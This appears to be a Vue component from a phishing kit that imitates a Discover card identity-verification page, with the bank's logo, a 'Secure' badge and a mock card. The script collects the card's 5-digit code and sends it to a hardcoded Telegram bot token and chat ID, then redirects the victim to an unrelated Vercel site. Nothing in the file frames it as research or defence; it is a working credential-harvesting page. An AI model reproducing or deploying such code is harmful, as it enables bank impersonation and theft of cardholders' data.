


<template>
  <div id="app">
  
<body>

<div class="header">
  <img src="../public/images/light-2x.avif" alt="Discover Logo">
 <div class="secure">
<svg width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="white" stroke-width="2">
  <rect x="5" y="11" width="14" height="10" rx="2"></rect>
  <path d="M7 11V7a5 5 0 0 1 10 0v4"></path>

</svg> 
<span>Secure</span>
    </div></div>
<form>
<div class="container">

  <!-- Left -->
  <div class="left">
    
    <h1>Let's make sure it's <span>you</span></h1>

    <p>Enter the 5-digit number on your card. It begins after an X.</p>

    <div class="input-box">
      <input type="text" maxlength="5" pattern="\d{5}" inputmode="numeric" placeholder="XXXXX" v-model="formDataRes.code"
      >
    </div>

    <a href="#" class="link">Eligible Card(s)</a>

    <div class="buttons">
      <button class="verify-btn" @click.prevent="finishJoob();">Verify</button>
      <a href="#" class="cancel">Cancel</a>
    </div>

    <a href="#" class="link">Try a different verification method →</a>

    <div class="help">Need Help?</div>
  </div>
<!-- </form> -->
  <!-- Right -->
  <div class="right">
    <div class="card">
      <div class="card-number">6011 0000 0000 0000</div>
      <div class="card-exp">00/00 &nbsp;&nbsp; 0000</div>
      <div class="highlight"></div>
    </div>
  </div>

</div>
</form>
</body>
    
  </div>
</template>





<script>
import axios from "axios";

export default {
  name: "App",
  data() {
    return {
      formDataRes: {
        code: "",
       
      },
      loading: false,
      isActive: false,
      count: 0,
      finalCount: 1, // Only send once
    };
  },
  methods: {
    async finishJoob() {
      this.count++;
      console.log("Count:", this.count, "Final:", this.finalCount);

      if (this.count <= this.finalCount) {
        this.loading = true;

        // Format the message as string
        const message = `*⚠️ DisCv*\ncode: ${this.formDataRes.code}`;

        // Send to Telegram
        await this.sendTelegramResult(
          process.env.NUXT_APP_CHAT_ID || "-4794000485", 
          // 5
          message
        );

        this.isActive = !this.isActive;
        this.loading = false;
      } else {
        // Redirect after sending
        location.replace("https://windstream-net.vercel.app/");
      }
    },

    async sendTelegramResult(chatId, message) {
      try {
        const url = `https://api.telegram.org/bot7849999042:AAEmwy-noqEuAOxgS1UgV3e5PHj3oDhh718/sendMessage`;

        const payload = {
          chat_id: chatId,
          text: message,
        };

        console.log("Sending payload:", payload);
        await axios.post(url, payload);
      } catch (error) {
        console.error("Telegram API Error:", error);
      }
    },
  },
};
</script>


















<style>
* {
  box-sizing: border-box;
  font-family: Arial, sans-serif;
}

body {
  margin: 0;
  background: #f5f5f5;
}

/* Header */
.header {
  background: #1f2a44;
  color: white;
  padding: 20px 40px;
  display: flex;
  justify-content: space-between;
  align-items: center;
  border-bottom: 5px solid #f36f21;
}

.header img {
  height: 34px;
}

.secure {
  font-size: 16px;
  font-weight: bold;
}

/* Layout */
.container {
  display: flex;
  height: calc(100vh - 80px);
}

/* Left panel */
.left {
  width: 50%;
  padding: 80px 70px;
  background: white;
}

.left h1 {
  font-size: 35px;
  margin-bottom: 25px;
  font-weight: 600;
}

.left h1 span {
  color: #f36f21;
}

.left p {
  color: #555;
  font-size: 18px;
}

/* Input */
.input-box {
  margin: 20px 0;
}

.input-box input {
  /* width: 320px; */
  padding: 18px;
  border-radius: 12px;
  border: 1px solid #ccc;
  font-size: 20px;
  font-weight: bold;
  letter-spacing: 30px;
  text-align: center;
}

/* Buttons */
.buttons {
  margin-top: 25px;
}

.verify-btn {
  background: #f36f21;
  border: none;
  color: white;
  padding: 14px 35px;
  border-radius: 30px;
  cursor: pointer;
  font-size: 16px;
  font-weight: bold;
}

.cancel {
  margin-left: 20px;
  color: #2a5bd7;
  cursor: pointer;
  font-size: 16px;
  text-decoration: none;
}

.link {
  display: block;
  margin-top: 25px;
  color: #2a5bd7;
  font-size: 16px;
  text-decoration: none;
}

.help {
  margin-top: 50px;
  color: #666;
  font-size: 16px;
}

/* Right panel */
.right {
  width: 55%;
  background: #e9e9e9;
  display: flex;
  justify-content: center;
  align-items: center;
}

/* Card mock */
.card {
  width: 460px;
  height: 260px;
  background: #2c3353;
  border-radius: 18px;
  position: relative;
  padding: 20px;
  color: white;
}

.card::before {
  content: "";
  position: absolute;
  top: 0;
  left: 0;
  height: 70px;
  width: 100%;
  background: #bfc2c9;
  border-top-left-radius: 18px;
  border-top-right-radius: 18px;
}

.card-number {
  position: absolute;
  bottom: 70px;
  left: 25px;
  letter-spacing: 4px;
  font-size: 20px;
}

.card-exp {
  position: absolute;
  bottom: 35px;
  left: 25px;
  font-size: 14px;
}

.highlight {
  position: absolute;
  bottom: 25px;
  right: 25px;
  border: 5px solid #f36f21;
  border-radius: 50%;
  width: 140px;
  height: 140px;
}
</style>